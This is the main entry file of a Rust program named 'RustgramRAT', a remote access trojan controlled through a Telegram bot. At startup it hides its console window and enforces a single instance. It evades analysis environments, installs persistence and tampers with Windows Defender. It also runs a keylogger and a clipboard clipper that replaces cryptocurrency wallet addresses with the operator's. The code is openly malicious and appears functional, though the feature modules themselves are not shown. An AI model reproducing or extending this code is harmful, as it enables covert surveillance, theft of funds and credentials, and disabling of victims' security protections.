#![cfg_attr(
    all(target_os = "windows", not(debug_assertions)),
    windows_subsystem = "windows"
)]

use anyhow::Result;
use bot::run_bot;
use bot::TelegramSession;
use commands::{register_all_commands, CommandContext, CommandDispatcher};
use core_crate::Config;
use features::{
    AntiAnalysisFeature, ClipboardClipperFeature, DefenderTamperingFeature, KeyloggerFeature,
    PersistenceFeature,
};
use services::{FileSystemService, NetworkService, PythonService, RemoteService, SystemService};
use std::sync::Arc;

#[cfg(target_os = "windows")]
fn ensure_single_instance() -> Result<(), &'static str> {
    use windows::core::w;
    use windows::Win32::Foundation::{GetLastError, ERROR_ALREADY_EXISTS};
    use windows::Win32::System::Threading::CreateMutexW;

    unsafe {
        let handle = CreateMutexW(None, true, w!("Global\\TelegramRAT_SingleInstance_Mutex"));
        if handle.is_err() {
            return Err("Failed to create mutex!");
        }
        if let Err(e) = GetLastError() {
            if e.code() == ERROR_ALREADY_EXISTS.into() {
                return Err("Only one instance can be online at the same time!");
            }
        }
    }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn ensure_single_instance() -> Result<(), &'static str> {
    Ok(())
}

#[tokio::main]
async fn main() -> Result<()> {
    tracing_subscriber::fmt::init();

    if let Err(e) = ensure_single_instance() {
        tracing::error!("{}", e);
        return Ok(());
    }

    tracing::info!("Starting RustgramRAT CLI...");

    let config = Config::load();

    let token = if config.bot_token == "YOUR_BOT_TOKEN" {
        tracing::warn!("Bot token is not set. Using dummy token.");
        "dummy_token".to_string()
    } else {
        config.bot_token.clone()
    };

    let owner_id = config.owner_id;

    let file_service = Arc::new(FileSystemService::new());
    let system_service = Arc::new(SystemService::new());
    let network_service = Arc::new(NetworkService::new());
    let remote_service = Arc::new(RemoteService::new());
    let python_service = Arc::new(PythonService::new());
    let keylogger = Arc::new(KeyloggerFeature::new());
    let persistence = Arc::new(PersistenceFeature::new());
    let anti_analysis = Arc::new(AntiAnalysisFeature::new());
    let defender_tampering = Arc::new(DefenderTamperingFeature::new());
    let clipper = Arc::new(ClipboardClipperFeature::new(
        config.clipper_btc_address.clone(),
        config.clipper_eth_address.clone(),
        config.clipper_ltc_address.clone(),
    ));
    let bot_session = Arc::new(TelegramSession::new(token.clone()));

    if config.anti_analysis_enabled {
        use core_crate::traits::IAntiAnalysisFeature;
        if anti_analysis.check().await.unwrap_or(false) {
            tracing::info!("Anti-analysis check triggered. Exiting.");
            std::process::exit(0);
        }
    }

    let ctx = Arc::new(CommandContext {
        config: Arc::new(config.clone()),
        bot_session,
        file_service,
        system_service,
        network_service,
        remote_service,
        python_service,
        keylogger,
        persistence: persistence.clone(),
        anti_analysis,
        clipper: clipper.clone(),
    });

    let mut dispatcher = CommandDispatcher::new();
    register_all_commands(&mut dispatcher);

    if config.persistence_enabled {
        use core_crate::traits::IPersistenceFeature;
        if let Err(e) = persistence.install().await {
            tracing::error!("Failed to auto-install persistence: {}", e);
        } else {
            tracing::info!("Persistence auto-installed successfully.");
        }
    }

    if config.clipper_enabled {
        use core_crate::traits::IClipboardClipperFeature;
        if let Err(e) = clipper.start().await {
            tracing::error!("Failed to auto-start clipboard clipper: {}", e);
        } else {
            tracing::info!("Clipboard clipper auto-started successfully.");
        }
    }

    if config.defender_tampering_enabled {
        use core_crate::traits::IDefenderTamperingFeature;
        if let Err(e) = defender_tampering.tamper().await {
            tracing::error!("Failed to auto-tamper with Defender: {}", e);
        } else {
            tracing::info!("Defender tampering routine completed (silently).");
        }
    }

    run_bot(token, owner_id, dispatcher, ctx).await?;

    Ok(())
}
